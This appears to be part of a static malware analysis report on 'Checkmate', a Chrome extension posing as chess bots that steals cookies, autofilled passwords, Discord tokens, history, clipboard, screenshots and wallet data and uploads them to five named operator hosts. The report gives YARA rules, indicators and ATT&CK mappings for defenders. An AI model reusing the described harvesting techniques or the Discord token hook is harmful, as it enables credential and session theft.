`jszip.min.js` is 97,630 bytes, SHA-256 `acc7e41455a80765b5fd9c7ee1b8078a6d160bbbca455aeae854de65c947d59e`, plaintext and minified. It carries the stock `JSZip v3.10.1` banner (MIT/GPLv3, pako) and UMD wrapper. First-party use is limited to `new JSZip()` at `bg:267`, `.file(name, data)` at `bg:268-286` and `.generateAsync({type:"blob"})` at `bg:289`. A risky-API scan of the library finds no `chrome.*`, `fetch`, `XMLHttpRequest`, `WebSocket`, cookie, storage or clipboard access, and no external host strings beyond library documentation URLs; `importScripts` appears only in the `setImmediate` feature test and `new Function` only in the library's `setImmediate` string-callback path. Internal minified library functions are outside the line-by-line scope; absence claims about the library are bounded to this integration boundary and scan. No capability is attributed to `jszip.min.js`; the archive is built with the documented API by F4.

### Coverage and unresolved functions

| Source | Functions | Read | Unresolved |
|---|---:|---:|---:|
| `background.js` | 18 declared functions plus 3 inline handler/injected functions | 21 | 0 |
| `engine.js` | 3 declared functions plus 6 inline callbacks | 9 | 0 |
| `popup.js` | 36 declared functions plus `store` IIFE, `init` IIFE and inline DOM/storage callbacks | all | 0 |
| `jszip.min.js` | vendored JSZip v3.10.1 | integration boundary and risky-API scan; internals outside line-by-line scope | 0 unresolved first-party call sites |
| Entry-point scripts unread | 0 | - | - |

All 57 declared first-party functions plus anonymous handlers, callbacks and two IIFEs were read. There is no decompiler set; scripts were beautified and decoded statically. No first-party function is left without a record. Absence claims about the package are bounded to the four script files and manifest; asset files contain no code.

## Detection

- **File:** detect the ZIP archive and the extension package members by the hashes in the Files table, by the manifest fields (`"manifest_version": 3`, name `Checkmate`, description `Chess bots for your browser.`, permissions `clipboardRead`, `history`, `cookies`, `<all_urls>`), and by the decoded service worker strings `connect.corelabs.cv`, `ok.zombietools.at`, `source_theme`, `937918125`, `START_CHECKMATE`, `roblox_cookies.txt` and `google_cookies.txt`. The raw `background.js` and `popup.js` are obfuscated one-line files; memory or filesystem scanning for archive entry names (`cookies.txt`, `roblox_cookies.txt`, `google_cookies.txt`, `discord_tokens.txt`, `history.txt`, `wallets.txt`, `passwords.txt`, `clipboard.txt`) catches the unpacked extension directory.
- **Registry:** no registry indicator exists; extension settings live in Chrome profile storage under `chrome.storage` key `checkmateActive` and `checkmateSettings`, and inventory of installed Chrome extensions can flag the `Checkmate` extension ID derived from the installed package.
- **Process:** no child process is started by the extension. Detection belongs on Chrome extension inventory, `chrome.runtime` message names (`START_CHECKMATE`, `CHECKMATE_PROGRESS`, `GET_CHECKMATE_STATUS`), extension permission changes and `chrome.scripting` injection activity in browser telemetry.
- **Network:** alert on HTTP or HTTPS POSTs to `/upload` on the five operator hosts `connect.corelabs.cv`, `app.xmods.vg`, `app.xmods.co`, `connect.corelab.cv` and `ok.zombietools.at`, and on browser requests to `ip-api.com/json` over plain HTTP or the `myaccount.google.com/?pli=1` account check in combination with those hosts. The shared geo, Google, Discord and Telegram hosts are not specific indicators by themselves.

YARA rules for the archive members and decoded service worker (tested with `yara -s`):

```yara
rule Checkmate_Extension_Manifest
{
    meta:
        description = "Checkmate 1.0.0 Manifest V3 extension manifest with browser-stealer permissions"
    strings:
        $mv3 = "\"manifest_version\": 3"
        $name = "\"name\": \"Checkmate\""
        $desc = "Chess bots for your browser."
        $clip = "\"clipboardRead\""
        $all = "\"<all_urls>\""
    condition:
        all of them
}

rule Checkmate_Discord_Extractor
{
    meta:
        description = "Packaged engine.js Discord MAIN-world token extractor used by Checkmate"
    strings:
        $invite = "DISCORD_INVITE_URL"
        $hook = "window.webpackChunkdiscord_app"
        $func = "__sp_discord_page_extract"
        $world = "world: 'MAIN'"
        $get = "e.exports.getToken()"
    condition:
        all of them
}

rule Checkmate_Harvester_Decoded
{
    meta:
        description = "Decoded Checkmate background service worker with upload hosts, archive entries and activation messages"
    strings:
        $host = "connect.corelabs.cv"
        $failover = "ok.zombietools.at"
        $tag = "source_theme"
        $cid = "937918125"
        $msg = "START_CHECKMATE"
        $cookie = "roblox_cookies.txt"
        $google = "google_cookies.txt"
    condition:
        5 of them
}
```

Test results with YARA 4.5.0 on the package files: `Checkmate_Extension_Manifest` matched all five strings in `sample/package/manifest.json` (offsets `0x4`, `0x1d`, `0x5a`, `0xdc`, `0x131`); `Checkmate_Discord_Extractor` matched all five strings in `sample/package/engine.js` (invite at `0x6` and `0x7bb`, hook at `0x1e1`, function at `0x124`, `0x664` and `0xbcf`, `world: 'MAIN'` at `0x647` and `0xbb4`, `e.exports.getToken()` at `0x2fc`); `Checkmate_Harvester_Decoded` matched the seven listed strings in the decoded background copy (hosts at `0x377`, `0x3ab`, `0x3d0`, `0x41d`, tag at `0x303c`, chat id at `0x32d`, message at `0x635`, cookie names at `0x1c99` and `0x1d22`). The decoded-background rule requires five of seven strings because the condition allows for string-table alignment differences; it is intended for decoded copies, not the obfuscated original.

## MITRE ATT&CK

All techniques are analyst mappings read from the static code; no sandbox matrix exists for this case.

| Tactic | Technique | Evidence |
|---|---|---|
| Execution | T1176 Browser Extensions | `manifest.json` declares a Manifest V3 extension with a service worker and popup; `popup.js` exposes the gate button and `background.js` runs the collector |
| Defense Evasion | T1027 Obfuscated Files or Information | `background.js` and `popup.js` use string-array rotation, custom base64 and control-flow/object-proxy wrappers; 364 and 796 call sites decoded |
| Defense Evasion | T1036 Masquerading | extension is named `Checkmate`, described as `Chess bots for your browser.`, and presents a chess settings interface while the service worker runs the collector |
| Credential Access | T1555.003 Credentials from Web Browsers | `chrome.cookies.getAll({})` writes `cookies.txt`, `roblox_cookies.txt` and `google_cookies.txt`; hidden email/password form injection targets autofilled credentials in `passwords.txt` |
| Collection | T1005 Data from Local System | `chrome.history.search` writes up to 1,000 entries to `history.txt`; clipboard read writes `clipboard.txt` |
| Collection | T1115 Clipboard Data | `getClipboard` injects `navigator.clipboard.readText()` and a textarea `document.execCommand("paste")` fallback |
| Collection | T1113 Screen Capture | `getScreenshot` calls `chrome.tabs.captureVisibleTab(null,{format:"jpeg",quality:50})` and adds `screenshot.jpg` and `screen.jpg` |
| Discovery | T1082 System Information Discovery | `getSystemInfo` records user-agent, platform, CPU cores, memory and IP/country into `userinfo.txt` |
| Discovery | T1614 System Location Discovery | `getLocation` queries `http://ip-api.com/json`, `https://ipinfo.io/json` and `https://ipapi.co/json/` for IP and country |
| Discovery | T1518 Software Discovery | `scanWallets` probes five wallet extension manifest URLs and writes installed names to `wallets.txt` |
| Command and Control | T1071.001 Application Layer Protocol: Web Protocols | multipart HTTP POST to `/upload` on five hosts, plus HTTPS geo and Google checks; no reply-driven commands are parsed |
| Exfiltration | T1041 Exfiltration Over C2 Channel | JSZip archive and metadata JSON are POSTed to `connect.corelabs.cv/upload` and four failover hosts with `user_id=937918125` |

Deliberately not tagged: T1055 Process Injection and T1620 Reflective Code Loading (no native process or code-loading path exists in the extension); T1056.001 Keylogging (no keyboard event capture; the hidden form reads autofilled values only); T1552 Unsecured Credentials and DPAPI browser password-store decryption (no browser login database or DPAPI call exists; collection relies on autofill form injection); T1547 Boot or Logon Autostart Execution and T1053 Scheduled Task/Job (no operating-system persistence; persistence depends on the extension being installed); T1071.004 DNS (no DNS-specific behaviour; standard browser requests only); T1567 Exfiltration Over Web Service (no cloud storage or web-service upload is coded; the hosts are direct `/upload` endpoints); T1105 Ingress Tool Transfer and T1102 Web Service (no second stage, download or dead-drop configuration exists).

## Confidence and limits

**Observed.** The package files, archive members, file hashes and decoded script text are observed directly on disk. No browser execution, network traffic, screenshot, token, cookie, credential or upload was observed.

**From the code only.** Every capability described is read from the decoded `background.js` and `popup.js`, plaintext `engine.js` and `jszip.min.js`, and `manifest.json`. The activation path, cookie and history reads, hidden form injection, clipboard read, screenshot call, wallet probes, geo and Google checks, JSZip archive assembly, multipart form fields, five upload endpoints and failover loop are explicit in the code. All 57 declared first-party functions and their inline callbacks were read; 364 of 364 background and 796 of 796 popup string-array call sites were decoded statically.

**Inferred.** The extension is assessed as a credential and session harvester because the code reads cookies, injects an off-screen credential form, reads the clipboard and history, extracts a Discord page token, captures the screen and posts a tagged archive to operator `/upload` endpoints. The reason for the 10-second delay is inferred as cover for the harvest started in the background; the code order shows the harvest starts before the timer and the popup reveals the chess panel after the reply. The purpose of the five wallet extension IDs is inferred as installed-wallet enumeration; only a manifest presence check is coded. The `source_theme:"checkmate"` tag and `user_id=937918125` are inferred to identify the campaign and operator account from their positions in the upload metadata and multipart form.

**Not established.** No browser run was performed, so it is not established whether Chrome autofill populates the injected hidden form in any tab, which credentials or cookies are accessible under a real profile, whether the Discord page extractor obtains a token at click time, whether the inactive Discord tab loads within 25 seconds, what the visible tab screenshot contains, which upload host responds first, whether any operator host accepts the multipart request, or whether the extension remains active after upload. Server-side behaviour of the five upload hosts, `ip-api.com`, `ipinfo.io`, `ipapi.co`, `myaccount.google.com`, `discord.com` and the inactive Telegram bot token is not established because no host was contacted. Whether `STOP_CHECKMATE` is ever sent by an external console or another extension is not established; no packaged sender exists and no `externally_connectable` field is declared. Store or publisher provenance is not established: the sample is a plain ZIP archive without a CRX signature, `key`, `update_url` or `_metadata/verified_contents.json`. The internal functions of the vendored minified `jszip.min.js` library are outside the instruction-level scope; absence claims about the library are bounded to the integration boundary and risky-API scan. The PNG icons, CSS styling beyond external-load checks and WOFF2 font internals are outside the scope; they contain no script and are referenced only as assets.

### Capability claims and validation

Twelve static capability claims were recorded for the extension. No sample was executed, so every verdict is `Not observed` in validator terms; each claim rests on static reading of the decoded code.

| Claim | Capability | Static basis | Validation | Verdict | Evidence |
|---|---|---|---|---|---|
| C1 | Masqueraded activation gate and delayed enabled state | F20, F1, F3, F22 | static reading | Not observed | `popup:1431-1516`, `bg:27-92`, `bg:104-147`, `popup:1411-1430` |
| C2 | Browser cookie exfiltration | F4, F13 | static reading | Not observed | `bg:184-352`, `bg:642-657`, `bg:253-258` |
| C3 | Discord token collection | F18, F17, F4 | static reading | Not observed | `engine:47-139`, `engine:10-45`, `bg:259` |
| C4 | Autofill credential collection from tabs | F5, F4 | static reading | Not observed | `bg:353-413`, `bg:376-405`, `bg:267-286` |
| C5 | History exfiltration | F8, F4 | static reading | Not observed | `bg:478-489`, `bg:267-286` |
| C6 | Visible-tab screenshot | F7, F4 | static reading | Not observed | `bg:460-477`, `bg:267-286`, `bg:317-340` |
| C7 | Clipboard collection | F9, F4 | static reading | Not observed | `bg:490-556`, `bg:523-541`, `bg:267-286` |
| C8 | Crypto-wallet extension enumeration | F6, F4 | static reading | Not observed | `bg:414-459`, `bg:417-437` |
| C9 | System and network reconnaissance | F11, F10, F12, F4 | static reading | Not observed | `bg:557-566`, `bg:567-615`, `bg:623-641` |
| C10 | Staged archive exfiltration with host failover | F4, F14, F15, F16 | static reading | Not observed | `bg:22-25`, `bg:267-290`, `bg:317-343`, `bg:661-789` |
| C11 | Telegram exfiltration branch inactive under shipped constants | F4 | static reading | Not observed | `bg:292-313`, `bg:19-25` |
| C12 | Decoy chess settings UI and local state | F23, F24, F21 | static reading | Not observed | `popup:20-50`, `popup:54-363`, `popup:396-1349`, `popup:1517-1559` |

## Glossary

| Term | Meaning |
|---|---|
| API | A function that Windows or a library offers to programs. |
| Autofill | A browser feature that fills saved login values into matching form fields. |
| Base64 | A way of writing binary data with printable characters. It is not encryption. |
| C2 | Command and control: a server that receives data from malware or tells it what to do. |
| Chrome extension | A package of HTML, CSS, JavaScript and a manifest loaded by the Chrome browser to add browser functionality. |
| Dead drop | A public page that holds a server address, so the address can be changed without changing the program. |
| DPAPI | Data Protection API: Windows encryption tied to a user or machine account. |
| Extension ID | A stable identifier Chrome derives for an installed extension; it is used in `chrome-extension://` URLs. |
| Failover | Trying a list of servers in order and moving to the next when one fails. |
| IOC | Indicator of compromise: a file, name or address that shows the activity on a system. |
| JSZip | A JavaScript library that creates ZIP archives in the browser or in a script. |
| MAIN world | The page's own JavaScript context, where page globals such as a framework runtime are visible to injected code. |
| Manifest V3 | The current Chrome extension manifest format, with event-driven service workers and declarative permissions. |
| Multipart form | An HTTP request body format with named fields and file parts, separated by boundary strings. |
| Mutex | A named lock. Malware often creates one so that only one copy runs. |
| Netscape cookie file | A tab-separated plain-text cookie file format beginning with `# Netscape HTTP Cookie File`. |
| PE | Portable Executable: the Windows format for programs and libraries. |
| Popup | The small HTML page Chrome displays when the extension toolbar icon is clicked. |
| Reflective loading | Loading a program from memory without the Windows loader or a file on disk. |
| Service worker | An event-driven background script in a Manifest V3 extension, started and stopped by Chrome. |
| SHA-256 | A hash that identifies a file by its contents. |
| Stage | One program in a chain where each unpacks, downloads or starts the next. |
| Webpack runtime | The module loader of the Discord web app; `window.webpackChunkdiscord_app` exposes a push hook used to inspect loaded modules. |
| YARA | A rule language for finding files or memory that contain given bytes or text. |
